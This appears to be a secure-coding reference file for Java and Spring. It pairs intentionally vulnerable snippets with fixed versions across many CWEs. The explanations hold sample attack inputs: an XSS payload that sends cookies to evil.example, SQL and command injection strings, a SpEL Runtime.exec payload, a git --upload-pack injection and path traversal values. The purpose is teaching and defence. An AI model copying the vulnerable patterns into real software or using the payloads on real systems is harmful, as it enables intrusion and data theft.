---
id: java
name: Java
ext: java
order: 3
frameworks: Spring Boot 3, Spring Security 6, JDBC
memoryNote: The JVM checks array bounds and manages memory, so these bugs usually become exceptions instead of memory corruption — which still matters for availability and data leaks. True memory corruption returns with sun.misc.Unsafe, JNI and off-heap buffers.
---

# CWE-79
applicability: native
context: Spring MVC

## Vulnerable
```java
@RestController
public class GreetingController {

    @GetMapping(value = "/greet", produces = MediaType.TEXT_HTML_VALUE)
    public String greet(@RequestParam String name) {
>>>         return "<h1>Hello, " + name + "!</h1>";
    }
}
```

## Secure
```java
import org.springframework.web.util.HtmlUtils;

@RestController
public class GreetingController {

    @GetMapping(value = "/greet", produces = MediaType.TEXT_HTML_VALUE)
    public String greet(@RequestParam String name) {
+++         return "<h1>Hello, " + HtmlUtils.htmlEscape(name) + "!</h1>";
    }
}

// Better: return a Thymeleaf view and use th:text="${name}" (escaped automatically).
// Avoid th:utext with user data.
```

## Why
The handler builds HTML by string concatenation. `?name=<script>fetch('//evil.example?c='+document.cookie)</script>` runs in the victim's browser.

## Fix
`HtmlUtils.htmlEscape` encodes HTML metacharacters. Template engines like Thymeleaf escape `th:text` by default, which is the more robust approach.

# CWE-89
applicability: native
context: JDBC

## Vulnerable
```java
public Optional<User> findUser(Connection conn, String username) throws SQLException {
>>>     String sql = "SELECT id, email FROM users WHERE username = '" + username + "'";
>>>     try (Statement st = conn.createStatement(); ResultSet rs = st.executeQuery(sql)) {
        return rs.next() ? Optional.of(new User(rs.getLong("id"), rs.getString("email")))
                         : Optional.empty();
    }
}
```

## Secure
```java
public Optional<User> findUser(Connection conn, String username) throws SQLException {
+++     String sql = "SELECT id, email FROM users WHERE username = ?";
+++     try (PreparedStatement ps = conn.prepareStatement(sql)) {
+++         ps.setString(1, username);
        try (ResultSet rs = ps.executeQuery()) {
            return rs.next() ? Optional.of(new User(rs.getLong("id"), rs.getString("email")))
                             : Optional.empty();
        }
    }
}
```

## Why
`username = "' OR '1'='1' --"` turns the query into "every user". Concatenated JPQL/HQL strings (`em.createQuery("... '" + x + "'")`) have the same problem.

## Fix
`PreparedStatement` sends the SQL and the values separately. With JPA, use named parameters (`:username`) or Spring Data derived queries.

# CWE-352
applicability: native
context: Spring Security 6

## Vulnerable
```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
>>>         .csrf(csrf -> csrf.disable())
        .authorizeHttpRequests(auth -> auth.anyRequest().authenticated())
        .formLogin(Customizer.withDefaults());
    return http.build();
}
```

## Secure
```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http
+++         .csrf(Customizer.withDefaults())   // on by default: token required for POST/PUT/PATCH/DELETE
        .authorizeHttpRequests(auth -> auth.anyRequest().authenticated())
        .formLogin(Customizer.withDefaults());
    return http.build();
}

// Thymeleaf forms get the hidden _csrf field automatically.
// application.properties:  server.servlet.session.cookie.same-site=lax
```

## Why
Disabling CSRF protection is a common "fix" when forms start failing with 403. With cookie-based sessions, any website can now submit forms to your app as the logged-in user.

## Fix
Keep Spring Security's CSRF protection on (it's the default) and include the token in forms or as a header for JavaScript clients. Only stateless APIs that don't use cookies for auth can safely disable it.

# CWE-862
applicability: native
context: Spring Security method security

## Vulnerable
```java
@RestController
@RequestMapping("/api/users")
public class UserAdminController {

    @DeleteMapping("/{id}")
    public ResponseEntity<Void> deleteUser(@PathVariable long id) {
>>>         userRepository.deleteById(id);
        return ResponseEntity.noContent().build();
    }
}
```

## Secure
```java
@Configuration
@EnableMethodSecurity
class MethodSecurityConfig {}

@RestController
@RequestMapping("/api/users")
public class UserAdminController {

    @DeleteMapping("/{id}")
+++     @PreAuthorize("hasRole('ADMIN')")
    public ResponseEntity<Void> deleteUser(@PathVariable long id) {
        userRepository.deleteById(id);
        return ResponseEntity.noContent().build();
    }
}
```

## Why
The app requires login globally, but any authenticated user can call `DELETE /api/users/1`. Nothing checks the caller's role.

## Fix
`@PreAuthorize` enforces the permission right at the method. Alternatively, protect URL patterns in the `SecurityFilterChain` with `.hasRole("ADMIN")`.

# CWE-787
applicability: limited
context: sun.misc.Unsafe off-heap memory

## Vulnerable
```java
// "Fast" off-heap record buffer using sun.misc.Unsafe
private final long base = UNSAFE.allocateMemory(16);

void setField(int offset, byte[] value) {        // offset/value from a network message
    for (int i = 0; i < value.length; i++) {
>>>         UNSAFE.putByte(base + offset + i, value[i]);
    }
}
```

## Secure
```java
import java.lang.foreign.Arena;
import java.lang.foreign.MemorySegment;
import java.lang.foreign.ValueLayout;

// Java 22+ Foreign Memory API: off-heap, but bounds-checked
private final MemorySegment record = Arena.ofAuto().allocate(16);

void setField(int offset, byte[] value) {
+++     if (offset < 0 || offset > record.byteSize() - value.length) {
+++         throw new IllegalArgumentException("field outside record");
+++     }
+++     MemorySegment.copy(value, 0, record, ValueLayout.JAVA_BYTE, offset, value.length);
}
```

## Why
`Unsafe.putByte` writes to a raw address with no checks. An attacker-chosen offset writes up to ~2 GB before or after the 16-byte block, into whatever native memory lives there — the JVM's own safety guarantees are bypassed.

## Fix
Validate offset and length, and use `MemorySegment` (or plain arrays/`ByteBuffer`), which throw `IndexOutOfBoundsException` instead of corrupting memory.

# CWE-22
applicability: native
context: Spring MVC + java.nio.file

## Vulnerable
```java
private static final Path BASE = Path.of("/srv/app/files");

@GetMapping("/download")
public ResponseEntity<Resource> download(@RequestParam String file) {
>>>     Path path = BASE.resolve(file);
    return ResponseEntity.ok(new FileSystemResource(path));
}
```

## Secure
```java
private static final Path BASE = Path.of("/srv/app/files").toAbsolutePath().normalize();

@GetMapping("/download")
public ResponseEntity<Resource> download(@RequestParam String file) {
+++     Path path = BASE.resolve(file).normalize();
+++     if (!path.startsWith(BASE) || !Files.isRegularFile(path)) {
+++         return ResponseEntity.notFound().build();
+++     }
    return ResponseEntity.ok(new FileSystemResource(path));
}
```

## Why
`?file=../../etc/passwd` escapes the base directory, and `resolve` returns the argument unchanged if it's absolute (`?file=/etc/passwd`).

## Fix
`normalize()` removes `..` segments; `Path.startsWith` compares whole path components, so the check can't be fooled by `/srv/app/files-old`. Use `toRealPath()` too if symlinks may exist inside `BASE`.

# CWE-416
applicability: limited
context: Pooled ByteBuffers

## Vulnerable
```java
public CompletableFuture<Message> readMessage(SocketChannel ch) throws IOException {
    ByteBuffer buf = bufferPool.acquire();
    ch.read(buf);
    buf.flip();
>>>     bufferPool.release(buf);                                    // returned too early
>>>     return CompletableFuture.supplyAsync(() -> decode(buf));    // runs later, buf may be reused
}
```

## Secure
```java
public CompletableFuture<Message> readMessage(SocketChannel ch) throws IOException {
    ByteBuffer buf = bufferPool.acquire();
    byte[] copy;
    try {
        ch.read(buf);
        buf.flip();
+++         copy = new byte[buf.remaining()];
+++         buf.get(copy);                                          // take what we need
    } finally {
        buf.clear();
+++         bufferPool.release(buf);                                // release after last use
    }
    return CompletableFuture.supplyAsync(() -> decode(ByteBuffer.wrap(copy)));
}
```

## Why
The garbage collector rules out classic use-after-free, but pooled resources reintroduce it: the buffer is back in the pool and may be filled with another connection's bytes before `decode` runs. (Netty's reference-counted `ByteBuf` is the same idea.)

## Fix
Release pooled resources only after their last use (`finally`), and copy out data that must outlive the borrow.

# CWE-125
applicability: limited
context: Reused buffer (Heartbleed pattern)

## Vulnerable
```java
private final byte[] scratch = new byte[64 * 1024];     // reused across connections

void echo(DataInputStream in, OutputStream out) throws IOException {
    int claimed = in.readUnsignedShort();                // length field from the client
    in.read(scratch, 0, claimed);                         // may read fewer bytes
>>>     out.write(scratch, 0, claimed);                       // echoes stale bytes too
}
```

## Secure
```java
void echo(DataInputStream in, OutputStream out) throws IOException {
    int claimed = in.readUnsignedShort();
+++     byte[] payload = in.readNBytes(claimed);              // fresh array, exactly what arrived
+++     if (payload.length != claimed) {
+++         throw new EOFException("payload shorter than declared length");
+++     }
    out.write(payload);
}
```

## Why
The JVM won't read outside the array, but *inside* the reused array sit bytes from previous connections. Echoing back `claimed` bytes when fewer arrived leaks them — the same effect as Heartbleed, without ever reading outside the array.

## Fix
Validate the declared length against what was actually received and don't share scratch buffers across trust boundaries.

# CWE-78
applicability: native
context: Spring MVC + ProcessBuilder

## Vulnerable
```java
@GetMapping("/ping")
public String ping(@RequestParam String host) throws IOException {
>>>     Process p = new ProcessBuilder("sh", "-c", "ping -c 1 " + host).start();
    return new String(p.getInputStream().readAllBytes());
}
```

## Secure
```java
private static final Pattern HOSTNAME = Pattern.compile("[A-Za-z0-9][A-Za-z0-9.-]{0,252}");

@GetMapping("/ping")
public String ping(@RequestParam String host) throws IOException {
+++     if (!HOSTNAME.matcher(host).matches()) {
+++         throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
+++     }
+++     Process p = new ProcessBuilder("ping", "-c", "1", "--", host).start();
    return new String(p.getInputStream().readAllBytes());
}
```

## Why
`sh -c` interprets the whole string, so `?host=x;id` runs `id`. (`Runtime.exec(String)` doesn't use a shell but splits on spaces, which is also easy to misuse.)

## Fix
Pass each argument separately to `ProcessBuilder` without a shell, validate against an allow-list, and use `--` before user input.

# CWE-94
applicability: native
context: Spring Expression Language (SpEL)

## Vulnerable
```java
private static final ExpressionParser PARSER = new SpelExpressionParser();

@PostMapping("/calc")
public Object calc(@RequestBody String expression) {
>>>     return PARSER.parseExpression(expression).getValue();
}
```

## Secure
```java
private static final ExpressionParser PARSER = new SpelExpressionParser();
private static final EvaluationContext CONTEXT =
+++         SimpleEvaluationContext.forReadOnlyDataBinding().build();   // no types, no method calls
private static final Pattern ARITHMETIC = Pattern.compile("[0-9+\\-*/(). ]{1,200}");

@PostMapping("/calc")
public Object calc(@RequestBody String expression) {
+++     if (!ARITHMETIC.matcher(expression).matches()) {
+++         throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
+++     }
+++     return PARSER.parseExpression(expression).getValue(CONTEXT);
}
```

## Why
The default SpEL context allows type references and method calls: `T(java.lang.Runtime).getRuntime().exec('id')` executes a command. Expression-language injection caused several critical Spring CVEs.

## Fix
Never evaluate user input with the full `StandardEvaluationContext`. Use `SimpleEvaluationContext` (which blocks types, constructors and bean references) plus a strict allow-list — or a dedicated math parser.

# CWE-120
applicability: limited
context: Fixed-size record encoding

## Vulnerable
```java
private static final int NAME_LEN = 32;

byte[] encodeRecord(int id, String name) {
    byte[] record = new byte[4 + NAME_LEN];
    ByteBuffer.wrap(record).putInt(id);
    byte[] nameBytes = name.getBytes(StandardCharsets.UTF_8);
>>>     System.arraycopy(nameBytes, 0, record, 4, nameBytes.length);
    return record;
}
```

## Secure
```java
private static final int NAME_LEN = 32;

byte[] encodeRecord(int id, String name) {
    byte[] nameBytes = name.getBytes(StandardCharsets.UTF_8);
+++     if (nameBytes.length > NAME_LEN) {
+++         throw new IllegalArgumentException("name exceeds " + NAME_LEN + " bytes");
+++     }
    byte[] record = new byte[4 + NAME_LEN];
    ByteBuffer.wrap(record).putInt(id);
    System.arraycopy(nameBytes, 0, record, 4, nameBytes.length);
    return record;
}
```

## Why
The copy uses the input's length, not the destination's. The JVM throws `ArrayIndexOutOfBoundsException` instead of overflowing — but in a message consumer that one "poison" message can crash the worker repeatedly. (Also note: 32 *characters* can be up to 128 UTF-8 bytes.)

## Fix
Check the input size against the destination before copying and reject or truncate deliberately, with a clear error.

# CWE-434
applicability: native
context: Spring MVC MultipartFile

## Vulnerable
```java
@PostMapping("/avatar")
public String upload(@RequestParam("avatar") MultipartFile file) throws IOException {
>>>     Path target = Path.of("src/main/resources/static/uploads", file.getOriginalFilename());
    file.transferTo(target);
    return "uploaded";
}
```

## Secure
```java
private static final Path UPLOAD_DIR = Path.of("/srv/app/uploads");   // outside static resources
private static final Map<String, byte[]> SIGNATURES = Map.of(
        "png", new byte[] {(byte) 0x89, 'P', 'N', 'G'},
        "jpg", new byte[] {(byte) 0xFF, (byte) 0xD8, (byte) 0xFF});

@PostMapping("/avatar")
public String upload(@RequestParam("avatar") MultipartFile file) throws IOException {
+++     String ext = StringUtils.getFilenameExtension(file.getOriginalFilename());
+++     ext = ext == null ? "" : ext.toLowerCase(Locale.ROOT);
+++     byte[] magic = SIGNATURES.get(ext);
+++     byte[] head = Arrays.copyOf(file.getBytes(), 4);
+++     if (magic == null || !Arrays.equals(Arrays.copyOf(head, magic.length), magic)) {
+++         throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
+++     }
+++     file.transferTo(UPLOAD_DIR.resolve(UUID.randomUUID() + "." + ext));
    return "uploaded";
}
// application.properties: spring.servlet.multipart.max-file-size=2MB
```

## Why
The user picks the filename and extension. `.html`/`.svg` files served from your domain enable stored XSS; on servlet containers that execute `.jsp`, an upload into a served directory can mean code execution. The raw name also allows `../` traversal.

## Fix
Allow-list extensions, check magic bytes, cap the size, generate the name server-side and store outside anything the server serves or executes.

# CWE-476
applicability: native
context: Spring Data

## Vulnerable
```java
@GetMapping("/users/{username}/city")
public String city(@PathVariable String username) {
    User user = userRepository.findByUsername(username);    // null when not found
>>>     return user.getAddress().getCity();
}
```

## Secure
```java
// Repository: Optional<User> findByUsername(String username);

@GetMapping("/users/{username}/city")
public String city(@PathVariable String username) {
+++     return userRepository.findByUsername(username)
+++             .map(User::getAddress)
+++             .map(Address::getCity)
+++             .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));
}
```

## Why
Unknown usernames return `null`, and `user.getAddress()` throws `NullPointerException`. Attackers can trigger 500 errors at will; in non-web code (batch jobs, consumers) an NPE often stops processing entirely.

## Fix
Model absence explicitly with `Optional` and translate it into a 404. Static analysis (`@Nullable`/`@NonNull` with NullAway or SpotBugs) catches the rest.

# CWE-121
applicability: limited
context: Recursive tree walking (Jackson)

## Vulnerable
```java
int depth(JsonNode node) {
    int max = 0;
    for (JsonNode child : node.path("children")) {
>>>         max = Math.max(max, depth(child));
    }
    return max + 1;
}
```

## Secure
```java
private static final int MAX_DEPTH = 64;

int depth(JsonNode root) {
    int best = 0;
    Deque<Map.Entry<JsonNode, Integer>> stack = new ArrayDeque<>();
    stack.push(Map.entry(root, 1));
    while (!stack.isEmpty()) {                       // explicit stack, no recursion
        var entry = stack.pop();
        int d = entry.getValue();
+++         if (d > MAX_DEPTH) {
+++             throw new IllegalArgumentException("document nested too deeply");
+++         }
        best = Math.max(best, d);
        for (JsonNode child : entry.getKey().path("children")) {
            stack.push(Map.entry(child, d + 1));
        }
    }
    return best;
}
```

## Why
Java can't smash its stack, but deep recursion on attacker-shaped input throws `StackOverflowError` — an `Error`, often not caught, which can kill the thread (related to CWE-674).

## Fix
Use iteration with an explicit depth limit. Jackson 2.15+ also caps nesting depth by default (`StreamReadConstraints`) — keep that limit low.

# CWE-502
applicability: native
context: Java serialization

## Vulnerable
```java
@PostMapping("/session/restore")
public String restore(@RequestBody byte[] body) throws Exception {
>>>     try (ObjectInputStream in = new ObjectInputStream(new ByteArrayInputStream(body))) {
>>>         UiState state = (UiState) in.readObject();
        return state.theme();
    }
}
```

## Secure
```java
public record UiState(String theme) {}

private final ObjectMapper mapper = new ObjectMapper();   // no default typing enabled

@PostMapping("/session/restore")
public String restore(@RequestBody String body) throws IOException {
+++     UiState state = mapper.readValue(body, UiState.class);   // plain data into a fixed type
+++     return "dark".equals(state.theme()) ? "dark" : "light";
}

// If native serialization is unavoidable, install an allow-list filter:
// in.setObjectInputFilter(ObjectInputFilter.Config.createFilter("com.example.UiState;!*"));
```

## Why
`readObject` instantiates whatever classes the stream names *before* the cast runs. Gadget chains in common libraries (e.g. Commons Collections) turn that into remote code execution.

## Fix
Use a data format such as JSON bound to a specific class, without polymorphic "default typing". If you must use Java serialization, restrict classes with an `ObjectInputFilter`.

# CWE-122
applicability: limited
context: Integer overflow in size calculation

## Vulnerable
```java
private static final int RECORD_SIZE = 64;

ByteBuffer readRecords(DataInputStream in) throws IOException {
    int count = in.readInt();                                       // from the file header
>>>     ByteBuffer buf = ByteBuffer.allocateDirect(count * RECORD_SIZE); // can overflow int
    for (int i = 0; i < count; i++) {
        buf.put(in.readNBytes(RECORD_SIZE));
    }
    return buf.flip();
}
```

## Secure
```java
private static final int RECORD_SIZE = 64;
private static final int MAX_RECORDS = 10_000;

ByteBuffer readRecords(DataInputStream in) throws IOException {
    int count = in.readInt();
+++     if (count < 0 || count > MAX_RECORDS) {
+++         throw new IOException("invalid record count: " + count);
+++     }
+++     ByteBuffer buf = ByteBuffer.allocateDirect(Math.multiplyExact(count, RECORD_SIZE));
    for (int i = 0; i < count; i++) {
        buf.put(in.readNBytes(RECORD_SIZE));
    }
    return buf.flip();
}
```

## Why
`count * RECORD_SIZE` wraps around for large counts (e.g. `0x04000001 * 64` = `64`), allocating a tiny buffer for a huge loop. Java turns the overflow into `BufferOverflowException` rather than heap corruption — but the same arithmetic in JNI or `Unsafe` code is a genuine heap overflow.

## Fix
Bound counts from untrusted input and use `Math.multiplyExact`/`addExact`, which throw on overflow.

# CWE-863
applicability: native
context: Spring MVC

## Vulnerable
```java
@PutMapping("/documents/{id}")
public Document update(@PathVariable long id, @RequestBody DocumentUpdate body,
                       Authentication auth) {
    Document doc = documents.findById(id).orElseThrow();
>>>     if (!doc.getOwner().equals(auth.getName()) && !doc.isShared()) {
        throw new AccessDeniedException("not allowed");
    }
    doc.setContent(body.content());
    return documents.save(doc);
}
```

## Secure
```java
@PutMapping("/documents/{id}")
public Document update(@PathVariable long id, @RequestBody DocumentUpdate body,
                       Authentication auth) {
    Document doc = documents.findById(id).orElseThrow();
+++     boolean canEdit = doc.getOwner().equals(auth.getName())
+++             || doc.getEditors().contains(auth.getName());
+++     if (!canEdit) {
        throw new AccessDeniedException("not allowed");
    }
    doc.setContent(body.content());
    return documents.save(doc);
}
```

## Why
The check exists but answers the wrong question: "shared" means *readable* by others, yet this logic lets anyone *edit* any shared document.

## Fix
Check the specific permission needed for the action (edit vs. view). Centralizing rules in a policy class or a `PermissionEvaluator` keeps them consistent.

# CWE-20
applicability: native
context: Spring MVC + Bean Validation

## Vulnerable
```java
public record AddToCart(long productId, int quantity) {}

@PostMapping("/cart")
public Cart add(@RequestBody AddToCart req, Authentication auth) {
    Product p = products.findById(req.productId()).orElseThrow();
>>>     return carts.add(auth.getName(), p, req.quantity(), p.getPrice() * req.quantity());
}
```

## Secure
```java
public record AddToCart(
        @Positive long productId,
+++         @Min(1) @Max(100) int quantity) {}

@PostMapping("/cart")
+++ public Cart add(@Valid @RequestBody AddToCart req, Authentication auth) {
    Product p = products.findById(req.productId())
            .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));
    return carts.add(auth.getName(), p, req.quantity(), p.getPrice() * req.quantity());
}
```

## Why
Nothing stops `"quantity": -10`, producing a negative total, or `2000000000`, which can overflow `int` math downstream.

## Fix
Declare constraints with Bean Validation and trigger them with `@Valid`; Spring returns 400 automatically when they fail.

# CWE-284
applicability: native
context: Spring Boot Actuator

## Vulnerable
```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(auth -> auth
>>>             .requestMatchers("/actuator/**").permitAll()
            .anyRequest().authenticated());
    return http.build();
}
// application.properties: management.endpoints.web.exposure.include=*
```

## Secure
```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(auth -> auth
+++             .requestMatchers(EndpointRequest.to(HealthEndpoint.class)).permitAll()
+++             .requestMatchers(EndpointRequest.toAnyEndpoint()).hasRole("OPS")
            .anyRequest().authenticated());
    return http.build();
}
// application.properties: management.endpoints.web.exposure.include=health,info
```

## Why
Exposing all Actuator endpoints publicly hands out `/actuator/env` (configuration, sometimes secrets), `/actuator/heapdump` (memory with passwords and tokens) and more.

## Fix
Expose only what you need and require a role for every management endpoint except health.

# CWE-200
applicability: native
context: Spring MVC + JPA

## Vulnerable
```java
@Entity
public class User {
    @Id Long id;
    String name;
    String email;
    String passwordHash;
    String mfaSecret;
}

@GetMapping("/api/me")
public User me(Authentication auth) {
>>>     return users.findByUsername(auth.getName()).orElseThrow();   // serializes every field
}
```

## Secure
```java
public record UserView(Long id, String name, String email) {
    static UserView of(User u) { return new UserView(u.id, u.name, u.email); }
}

@GetMapping("/api/me")
public UserView me(Authentication auth) {
+++     return UserView.of(users.findByUsername(auth.getName()).orElseThrow());
}
// application.properties: server.error.include-stacktrace=never
```

## Why
Jackson serializes every getter/field of the entity, so the password hash and MFA secret go to the client. Adding a field to the entity later silently adds it to the API.

## Fix
Return dedicated response records (DTOs) listing exactly the fields to expose, and keep stack traces out of error responses.

# CWE-306
applicability: native
context: Spring Security 6

## Vulnerable
```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(auth -> auth
            .requestMatchers("/admin/**").authenticated()
>>>             .anyRequest().permitAll());                   // everything else is open
    return http.build();
}

@PostMapping("/internal/reset-config")
public void resetConfig() { config.resetToDefaults(); }
```

## Secure
```java
@Bean
SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(auth -> auth
            .requestMatchers("/login", "/health", "/css/**").permitAll()
            .requestMatchers("/internal/**", "/admin/**").hasRole("ADMIN")
+++             .anyRequest().authenticated());               // deny by default
    return http.build();
}
```

## Why
Security was configured as "allow unless listed". The new `/internal/reset-config` endpoint isn't listed, so it requires no login at all.

## Fix
Flip the default: list public paths explicitly and require authentication for everything else, so new endpoints are protected automatically.

# CWE-918
applicability: native
context: java.net.http.HttpClient

## Vulnerable
```java
@PostMapping("/preview")
public String preview(@RequestBody PreviewRequest req) throws Exception {
>>>     HttpRequest request = HttpRequest.newBuilder(URI.create(req.url())).build();
    return extractTitle(client.send(request, BodyHandlers.ofString()).body());
}
```

## Secure
```java
private final HttpClient client = HttpClient.newBuilder()
+++         .followRedirects(HttpClient.Redirect.NEVER)
        .connectTimeout(Duration.ofSeconds(5)).build();

static boolean isPublic(URI uri) throws UnknownHostException {
    if (!Set.of("http", "https").contains(uri.getScheme()) || uri.getHost() == null) return false;
    for (InetAddress a : InetAddress.getAllByName(uri.getHost())) {
+++         if (a.isLoopbackAddress() || a.isSiteLocalAddress() || a.isLinkLocalAddress()
+++                 || a.isAnyLocalAddress() || a.isMulticastAddress()
+++                 || (a instanceof Inet6Address && (a.getAddress()[0] & 0xFE) == 0xFC)) {
            return false;                     // private, loopback, 169.254.x.x, fc00::/7 ...
        }
    }
    return true;
}

@PostMapping("/preview")
public String preview(@RequestBody PreviewRequest req) throws Exception {
    URI uri = URI.create(req.url());
+++     if (!isPublic(uri)) throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
    HttpRequest request = HttpRequest.newBuilder(uri).timeout(Duration.ofSeconds(5)).build();
    return extractTitle(client.send(request, BodyHandlers.ofString()).body());
}
```

## Why
The server fetches any URL, including `http://169.254.169.254/latest/meta-data/` (cloud credentials) and internal-only services.

## Fix
Allow only http(s), resolve and reject internal address ranges, and don't follow redirects. Prefer an allow-list of hosts when the feature permits it; pin the validated IP or use an egress proxy to rule out DNS rebinding.

# CWE-77
applicability: native
context: ProcessBuilder (argument injection)

## Vulnerable
```java
@PostMapping("/import")
public void importRepo(@RequestBody ImportRequest req) throws Exception {
    Path dest = Files.createTempDirectory("import");
>>>     new ProcessBuilder("git", "clone", req.repoUrl(), dest.toString()).start().waitFor();
}
```

## Secure
```java
private static final Pattern REPO_URL =
        Pattern.compile("https://github\\.com/[\\w.-]+/[\\w.-]+(\\.git)?");

@PostMapping("/import")
public void importRepo(@RequestBody ImportRequest req) throws Exception {
+++     if (!REPO_URL.matcher(req.repoUrl()).matches()) {
+++         throw new ResponseStatusException(HttpStatus.BAD_REQUEST);
+++     }
    Path dest = Files.createTempDirectory("import");
+++     Process p = new ProcessBuilder("git", "clone", "--", req.repoUrl(), dest.toString()).start();
    if (!p.waitFor(2, TimeUnit.MINUTES)) p.destroyForcibly();
}
```

## Why
No shell is used, but `repoUrl = "--upload-pack=touch /tmp/pwned"` is interpreted by git as an option that runs a command — argument injection.

## Fix
Validate input against a strict pattern and place `--` before positional arguments.

# CWE-639
applicability: native
context: Spring Data JPA

## Vulnerable
```java
@GetMapping("/invoices/{id}")
public Invoice get(@PathVariable long id) {
>>>     return invoices.findById(id)
            .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));
}
```

## Secure
```java
// Repository: Optional<Invoice> findByIdAndOwner(long id, String owner);

@GetMapping("/invoices/{id}")
public Invoice get(@PathVariable long id, Authentication auth) {
+++     return invoices.findByIdAndOwner(id, auth.getName())
            .orElseThrow(() -> new ResponseStatusException(HttpStatus.NOT_FOUND));
}
```

## Why
Authenticated users can enumerate `/invoices/1`, `/invoices/2`, ... and read everyone's invoices.

## Fix
Scope the query by the current user so other users' records simply don't exist from their point of view.

# CWE-770
applicability: native
context: Spring Data paging

## Vulnerable
```java
@GetMapping("/api/items")
public List<Item> list(@RequestParam(defaultValue = "0") int page,
                       @RequestParam(defaultValue = "50") int size) {
>>>     return items.findAll(PageRequest.of(page, size)).getContent();
}
```

## Secure
```java
private static final int MAX_PAGE_SIZE = 100;

@GetMapping("/api/items")
public List<Item> list(@RequestParam(defaultValue = "0") int page,
                       @RequestParam(defaultValue = "50") int size) {
+++     int safeSize = Math.clamp(size, 1, MAX_PAGE_SIZE);   // Java 21+
+++     int safePage = Math.max(page, 0);
    return items.findAll(PageRequest.of(safePage, safeSize, Sort.by("id"))).getContent();
}
// Add rate limiting (e.g. Bucket4j or your API gateway) and request-size limits.
```

## Why
`?size=50000000` asks the database and JVM to materialize millions of rows at once — easy memory exhaustion.

## Fix
Clamp page sizes, paginate with a stable sort, and rate-limit clients.

# CWE-798
applicability: native
context: Spring Boot, JDBC

## Vulnerable
```java
@Configuration
public class DataSourceConfig {

    @Bean
    public DataSource dataSource() {
        HikariDataSource ds = new HikariDataSource();
        ds.setJdbcUrl("jdbc:postgresql://db.internal.example:5432/orders");
        ds.setUsername("orders_app");
>>>         ds.setPassword("Sup3rS3cret!");
        return ds;
    }
}
```

## Secure
```java
@Configuration
public class DataSourceConfig {

    @Bean
    public DataSource dataSource(
            @Value("${db.url}") String url,
            @Value("${db.username}") String username,
+++             @Value("${db.password}") String password) { // resolved from env / Vault at startup
        HikariDataSource ds = new HikariDataSource();
        ds.setJdbcUrl(url);
        ds.setUsername(username);
+++         ds.setPassword(password);
        return ds;
    }
}
```

## Why
The password is a string constant, so it ends up in Git history and in the compiled `.class` file inside the JAR. Anyone with the JAR can recover it with `javap -c` or simply `strings`, and changing the password means rebuilding and redeploying.

## Fix
Spring resolves `${db.password}` at startup from environment variables (`DB_PASSWORD`) or a secret backend such as Spring Cloud Vault or AWS Secrets Manager. If the property is missing, startup fails. Even better, use short-lived database credentials (Vault's database engine or cloud IAM database auth) so there is no long-lived password at all.

# CWE-915
applicability: native
context: Spring Boot, Spring Data JPA

## Vulnerable
```java
@PutMapping("/api/me")
public UserAccount updateProfile(@AuthenticationPrincipal AppUser me,
>>>                                  @RequestBody UserAccount input) {
>>>     input.setId(me.getId());
>>>     return users.save(input);          // JPA entity bound straight from JSON
}

@Entity
class UserAccount {
    @Id Long id;
    String displayName, bio;
    String role;                           // "USER" or "ADMIN"
    boolean emailVerified;
}
```

## Secure
```java
+++ public record ProfileUpdate(@Size(max = 50) String displayName,
+++                             @Size(max = 500) String bio) { }

@PutMapping("/api/me")
public ProfileView updateProfile(@AuthenticationPrincipal AppUser me,
+++                                  @Valid @RequestBody ProfileUpdate input) {
+++     UserAccount user = users.findById(me.getId()).orElseThrow();
+++     user.setDisplayName(input.displayName());
+++     user.setBio(input.bio());
    return ProfileView.of(users.save(user));
}
```

## Why
Jackson fills *every* property of the `UserAccount` entity it finds in the JSON, so `{"displayName": "Ann", "role": "ADMIN", "emailVerified": true}` is saved as-is. Because the whole entity is replaced, fields the client leaves out are reset too.

## Fix
The request binds to a `ProfileUpdate` record that only has the two editable fields, so `role` has nowhere to land. The entity is loaded from the database and only those two fields are copied onto it. Adding `spring.jackson.deserialization.fail-on-unknown-properties=true` makes extra fields fail with a 400 instead of being dropped silently.
